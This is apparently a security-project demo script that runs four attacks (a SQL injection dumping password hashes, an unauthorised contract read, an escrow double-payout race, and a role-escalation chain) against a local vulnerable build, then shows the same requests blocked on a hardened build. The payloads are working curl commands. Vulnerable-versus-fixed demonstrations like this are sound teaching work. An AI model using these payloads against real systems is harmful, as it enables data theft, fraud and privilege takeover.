#!/bin/bash
# TrustLane - Phase 4 live demonstration script. LOCAL USE ONLY, synthetic data.
# Shows 4 representative attacks succeeding on the VULNERABLE build, then the identical attacks
# failing on the HARDENED build. Runs unattended. From the repo root:
#   bash demo/live_demo.sh
#
# Exit code: 0 only if every attack succeeded on vulnerable AND was blocked on hardened.
#            1 if any check did not give the expected result (or a server failed to start).
#
# Requires: Node.js 20+, `npm install` already run in backend/ and backend-hardened/, and a local
# PostgreSQL 16 database the script may wipe. It drops and recreates the public schema of
# DATABASE_URL before each half (default below), then loads:
#   vulnerable half: db/schema.sql
#   hardened half:   db/schema.sql + db/02-hardened.sql   (the promo UNIQUE constraint etc. come from
#                    the hardened schema file; this script does not add any constraint itself)
# Ports: vulnerable API on VULN_PORT (default 4000), hardened API on HARD_PORT (default 4100).

set -uo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
DATABASE_URL="${DATABASE_URL:-postgres://trustlane:trustlane_dev@localhost:5432/trustlane}"
VULN_PORT="${VULN_PORT:-4000}"
HARD_PORT="${HARD_PORT:-4100}"
TMP="$(mktemp -d)"
PASS="\033[32mEXPLOIT SUCCEEDED\033[0m"
FAIL="\033[31mBLOCKED\033[0m"
PROBLEMS=0
SERVER_PID=""
problem(){ PROBLEMS=$((PROBLEMS+1)); echo -e "\033[1;31m  !! UNEXPECTED: $1\033[0m"; }
pause(){ sleep 1; }
hr(){ echo "--------------------------------------------------------------------"; }
section(){ echo; hr; echo -e "\033[1;34m$1\033[0m"; hr; }

stop_api(){
  if [ -n "$SERVER_PID" ]; then kill "$SERVER_PID" 2>/dev/null; wait "$SERVER_PID" 2>/dev/null; SERVER_PID=""; fi
}
cleanup(){ stop_api; rm -rf "$TMP"; }
trap cleanup EXIT

# json <js-expression on d> : reads JSON from stdin and prints the expression ('' on any error)
json(){ node -e "let s='';process.stdin.on('data',c=>s+=c).on('end',()=>{try{const d=JSON.parse(s);const v=($1);console.log(v===undefined||v===null?'':v)}catch(e){console.log('')}})"; }

# reset_db <schema files...> : wipe the public schema of DATABASE_URL and load the given files in order
reset_db(){
  (cd "$ROOT/backend-hardened" && DATABASE_URL="$DATABASE_URL" node -e "
    const fs = require('fs'); const { Client } = require('pg');
    (async () => {
      const c = new Client({ connectionString: process.env.DATABASE_URL }); await c.connect();
      await c.query('DROP SCHEMA public CASCADE; CREATE SCHEMA public;');
      for (const f of process.argv.slice(1)) await c.query(fs.readFileSync(f, 'utf8'));
      await c.end();
    })().catch((e) => { console.error('database reset failed: ' + e.message); process.exit(1); });
  " "$@") || { echo "cannot reset $DATABASE_URL"; exit 1; }
}

# start_api <dir> <port> : seed and start a backend, wait until /health answers
start_api(){
  cd "$ROOT/$1" || exit 1
  node src/seed.js > /dev/null || { echo "seed failed in $1"; exit 1; }
  PORT="$2" node src/server.js > "$TMP/$1.log" 2>&1 &
  SERVER_PID=$!
  for _ in $(seq 1 40); do curl -s "http://localhost:$2/health" > /dev/null && break; sleep 0.25; done
  HEALTH=$(curl -s "http://localhost:$2/health")
  echo "Health check: $HEALTH"
  [ -n "$HEALTH" ] || { echo "API in $1 did not start:"; cat "$TMP/$1.log"; exit 1; }
}

login(){ curl -s -X POST "$API/auth/login" -H 'Content-Type: application/json' -H 'X-Requested-With: TrustLaneApp' -d "{\"email\":\"$1\",\"password\":\"Password123!\"}" | json 'd.accessToken'; }
H='X-Requested-With: TrustLaneApp'   # ignored by the vulnerable build, required by the hardened one (FIX-V09)
SQLI="category=x' UNION SELECT id,0,'u',email,password_hash,0,role::text,created_at FROM users--"

# =====================================================================
section "PART 1 of 2: VULNERABLE BUILD  (branch: vulnerable, tag v0.2-vuln-complete)"
# =====================================================================
reset_db "$ROOT/db/schema.sql"
export DATABASE_URL JWT_SECRET=trustlane123
API="http://localhost:$VULN_PORT/api/v1"
start_api backend "$VULN_PORT"
pause

section "Attack 1/4 - V07 SQL Injection: dump every user's password hash via job search"
C1=$(login client1@trustlane.test)
echo "curl -G \"$API/jobs\" --data-urlencode \"$SQLI\""
RESP=$(curl -s -G "$API/jobs" --data-urlencode "$SQLI" -H "Authorization: Bearer $C1")
echo "$RESP" | head -c 400; echo
COUNT=$(echo "$RESP" | json 'Array.isArray(d)?d.filter(r=>/^\$2[aby]\$/.test(r.category)).length:0')
if [ "${COUNT:-0}" -gt 0 ]; then echo -e "$PASS - dumped $COUNT user rows including bcrypt hashes"; else echo -e "$FAIL"; problem "V07 should succeed on the vulnerable build"; fi
pause

section "Attack 2/4 - V03 BOLA: Freelancer2 (uninvolved) reads Client1's private contract"
F2=$(login free2@trustlane.test)
CODE=$(curl -s -o "$TMP/r.json" -w "%{http_code}" "$API/contracts/1" -H "Authorization: Bearer $F2")
cat "$TMP/r.json"
if [ "$CODE" = "200" ]; then echo -e "\n$PASS - HTTP 200, full contract and milestone amounts leaked"; else echo -e "\n$FAIL (HTTP $CODE)"; problem "V03 should succeed on the vulnerable build"; fi
pause

section "Attack 3/4 - V12 Escrow race: fund+submit+approve milestone 2, then fire 5 concurrent releases"
F1=$(login free1@trustlane.test)
curl -s -X POST "$API/milestones/2/fund" -H "Authorization: Bearer $C1" > /dev/null
curl -s -X POST "$API/milestones/2/submit" -H "Authorization: Bearer $F1" > /dev/null
curl -s -X POST "$API/milestones/2/approve" -H "Authorization: Bearer $C1" > /dev/null
echo "firing 5 concurrent POST /milestones/2/release ..."
PIDS=()
for i in 1 2 3 4 5; do curl -s -o /dev/null -X POST "$API/milestones/2/release" -H "Authorization: Bearer $C1" & PIDS+=($!); done
wait "${PIDS[@]}"   # only the curls: a bare `wait` would also wait for the API server
sleep 1
BAL=$(curl -s "$API/wallet" -H "Authorization: Bearer $F1" | json 'd.balanceCents')
echo "freelancer balance after 5 concurrent releases of an 80,000-cent milestone: $BAL"
if [ "${BAL:-0}" -gt 72000 ]; then echo -e "$PASS - paid out $((BAL/72000))x instead of once ($BAL cents instead of 72000)"; else echo -e "$FAIL"; problem "V12 should pay out more than once on the vulnerable build"; fi
pause

section "Attack 4/4 - CHAIN A: Freelancer -> full Platform Admin (V06 -> V01 -> V04)"
echo "step 1: PATCH /me {role:admin}"
curl -s -X PATCH "$API/me" -H "Authorization: Bearer $F2" -H 'Content-Type: application/json' -d '{"role":"admin"}'
echo; echo "step 2: re-login for a fresh token"
F2ADMIN=$(login free2@trustlane.test)
echo "step 3: use it on an admin-only route (approve a withdrawal)"
WID=$(curl -s -X POST "$API/wallet/withdrawals" -H "Authorization: Bearer $C1" -H 'Content-Type: application/json' -d '{"amountCents":1000}' | json 'd.id')
CODE=$(curl -s -o "$TMP/r.json" -w "%{http_code}" -X POST "$API/admin/withdrawals/${WID:-1}/approve" -H "Authorization: Bearer $F2ADMIN")
cat "$TMP/r.json"
if [ "$CODE" = "200" ]; then echo -e "\n$PASS - a Freelancer account now holds Platform Admin rights"; else echo -e "\n$FAIL (HTTP $CODE)"; problem "Chain A should succeed on the vulnerable build"; fi
stop_api

# =====================================================================
section "PART 2 of 2: HARDENED BUILD  (branch: hardened, tag v1.0-final)"
# =====================================================================
reset_db "$ROOT/db/schema.sql" "$ROOT/db/02-hardened.sql"
export JWT_SECRET="$(node -e "console.log(require('crypto').randomBytes(32).toString('hex'))")"
export ALLOWED_ORIGINS=http://localhost:5173
# Relaxed only because this script logs in many times from one IP (report section 7.1).
# The production limit (8 per 15 min) is proven separately: bash poc/run_hardened.sh v14
export LOGIN_RATE_MAX=1000
API="http://localhost:$HARD_PORT/api/v1"
start_api backend-hardened "$HARD_PORT"
pause

section "Attack 1/4 RETEST - V07 SQL Injection (identical payload)"
C1=$(login client1@trustlane.test)
RESP=$(curl -s -G "$API/jobs" --data-urlencode "$SQLI" -H "Authorization: Bearer $C1")
echo "$RESP"
COUNT=$(echo "$RESP" | json 'Array.isArray(d)?d.length:-1')
if [ "$COUNT" = "0" ]; then echo -e "$FAIL - the injection is treated as a literal string, no rows leaked"; else echo -e "$PASS (unexpected!)"; problem "V07 should be blocked on the hardened build"; fi
pause

section "Attack 2/4 RETEST - V03 BOLA (identical request)"
F2=$(login free2@trustlane.test)
CODE=$(curl -s -o "$TMP/r.json" -w "%{http_code}" "$API/contracts/1" -H "Authorization: Bearer $F2")
cat "$TMP/r.json"
if [ "$CODE" = "403" ]; then echo -e "\n$FAIL - HTTP 403, ownership check rejected the request"; else echo -e "\n$PASS (unexpected! HTTP $CODE)"; problem "V03 should be blocked on the hardened build"; fi
pause

section "Attack 3/4 RETEST - V12 Escrow race (identical 5 concurrent releases)"
F1=$(login free1@trustlane.test)
curl -s -X POST "$API/milestones/2/fund" -H "Authorization: Bearer $C1" -H "$H" > /dev/null
curl -s -X POST "$API/milestones/2/submit" -H "Authorization: Bearer $F1" -H "$H" > /dev/null
curl -s -X POST "$API/milestones/2/approve" -H "Authorization: Bearer $C1" -H "$H" > /dev/null
echo "firing the SAME 5 concurrent POST /milestones/2/release ..."
PIDS=()
for i in 1 2 3 4 5; do curl -s -o "$TMP/race_$i.json" -X POST "$API/milestones/2/release" -H "Authorization: Bearer $C1" -H "$H" & PIDS+=($!); done
wait "${PIDS[@]}"
for i in 1 2 3 4 5; do echo "  attempt $i: $(cat "$TMP/race_$i.json")"; done
BAL=$(curl -s "$API/wallet" -H "Authorization: Bearer $F1" | json 'd.balanceCents')
echo "freelancer balance after the SAME 5 concurrent releases: $BAL"
if [ "$BAL" = "72000" ]; then echo -e "$FAIL - paid out exactly once (72000), the other 4 requests were rejected"; else echo -e "$PASS (unexpected! balance=$BAL)"; problem "V12 should pay out exactly once on the hardened build"; fi
pause

section "Attack 4/4 RETEST - CHAIN A (identical first step)"
echo "step 1: PATCH /me {role:admin}"
CODE=$(curl -s -o "$TMP/r.json" -w "%{http_code}" -X PATCH "$API/me" -H "Authorization: Bearer $F2" -H 'Content-Type: application/json' -H "$H" -d '{"role":"admin"}')
cat "$TMP/r.json"
if [ "$CODE" = "400" ]; then echo -e "\n$FAIL - HTTP 400, 'role' is not an accepted field; the chain cannot even begin"; else echo -e "\n$PASS (unexpected! HTTP $CODE)"; problem "Chain A step 1 should be rejected on the hardened build"; fi
stop_api

if [ "$PROBLEMS" -eq 0 ]; then
  section "DEMO COMPLETE - all 4 attacks succeeded on vulnerable, all 4 were blocked on hardened"
  exit 0
fi
section "DEMO FAILED - $PROBLEMS check(s) did not give the expected result (see UNEXPECTED lines above)"
exit 1
